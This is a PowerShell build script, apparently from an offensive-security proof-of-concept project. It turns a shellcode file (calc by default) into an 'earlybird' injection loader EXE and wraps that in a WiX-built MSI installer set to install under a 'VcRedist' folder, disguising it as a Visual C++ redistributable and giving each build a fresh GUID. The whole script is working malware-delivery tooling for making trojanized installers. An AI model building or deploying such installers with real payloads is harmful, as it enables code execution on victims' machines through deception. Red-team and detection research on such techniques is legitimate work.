param(
    [string]$Shellcode,
    [ValidateSet("auto","x64","x86")]
    [string]$Arch = "auto",
    [string]$InstallDir = '[%LOCALAPPDATA]\VcRedist'
)

$ErrorActionPreference = "Stop"

# Auto-detect arch from shellcode filename
if ($Arch -eq "auto") {
    if ($Shellcode -and (Split-Path $Shellcode -Leaf) -match '86') { $Arch = "x86" }
    else { $Arch = "x64" }
}
$baseDir = Split-Path -Parent (Split-Path -Parent (Split-Path -Parent $PSScriptRoot))
$pocDir = $PSScriptRoot

# Resolve shellcode path
if (-not $Shellcode) {
    if ($Arch -eq "x64") { $Shellcode = Join-Path $baseDir "shellcode\calc64.bin" }
    else { $Shellcode = Join-Path $baseDir "shellcode\calc86.bin" }
}

if (-not [System.IO.Path]::IsPathRooted($Shellcode)) {
    $candidates = @(
        (Join-Path $baseDir $Shellcode),
        (Join-Path $pocDir $Shellcode)
    )
    $resolved = $candidates | Where-Object { Test-Path $_ } | Select-Object -First 1
    if ($resolved) { $Shellcode = $resolved }
}

if (-not (Test-Path $Shellcode)) {
    Write-Error "Shellcode file not found: $Shellcode"
    exit 1
}

Write-Host "`n[+] Shellcode   : $Shellcode" -ForegroundColor Cyan
Write-Host "[+] Arch        : $Arch" -ForegroundColor Cyan
Write-Host "[+] InstallDir  : $InstallDir" -ForegroundColor Cyan

$loader    = Join-Path $baseDir "loader\generateLoader.py"
$candle    = Join-Path $baseDir "tools\wix\candle.exe"
$light     = Join-Path $baseDir "tools\wix\light.exe"
$python    = "uv"

$buildDir  = Join-Path $pocDir "build"
if (-not (Test-Path $buildDir)) { New-Item -ItemType Directory -Path $buildDir | Out-Null }

$wxsSrc    = Join-Path $pocDir "src\poc-1-exe.wxs"
$wxsBuild  = Join-Path $buildDir "poc-1-exe.wxs"
$msiOut    = Join-Path $buildDir "poc-1-exe.msi"
$loaderExe = Join-Path $buildDir "loader.exe"

# Step 1: Build shellcode loader EXE
Write-Host "`n[+] Step 1: Building shellcode loader EXE..." -ForegroundColor Green
& $python run --project (Split-Path $loader) $loader $Shellcode -o $loaderExe -c $Arch -t earlybird

# Step 2: Prepare WXS with random UpgradeCode GUID
Write-Host "`n[+] Step 2: Preparing WXS with fresh GUID..." -ForegroundColor Green
$guid = [guid]::NewGuid().ToString().ToUpper()
$wxsContent = Get-Content $wxsSrc -Raw
$componentGuid = [guid]::NewGuid().ToString().ToUpper()
$wxsContent = $wxsContent -replace "AAAAAAAA-BBBB-CCCC-DDDD-EEEEEEEEEEEE", $guid
$wxsContent = $wxsContent -replace "CHANGEME_4", $componentGuid
$wxsContent = $wxsContent.Replace('[%LOCALAPPDATA]\VcRedist', $InstallDir)
Set-Content -Path $wxsBuild -Value $wxsContent -Encoding UTF8

# Step 3: Compile WXS
Write-Host "`n[+] Step 3: Compiling .wxs into .wixobj..." -ForegroundColor Green
& $candle $wxsBuild -arch $Arch -out "$buildDir\"
$wixobj = $wxsBuild -replace "\.wxs$", ".wixobj"

# Step 4: Link into MSI
Write-Host "`n[+] Step 4: Linking .wixobj into .msi..." -ForegroundColor Green
& $light -ext WixUIExtension -cultures:en-us -dcl:high -out $msiOut $wixobj

# Cleanup temp files
Remove-Item "$buildDir\*.wixpdb" -Force -ErrorAction SilentlyContinue
Remove-Item "$buildDir\*.wixobj" -Force -ErrorAction SilentlyContinue

Write-Host "`n[+] Done: $msiOut" -ForegroundColor Green
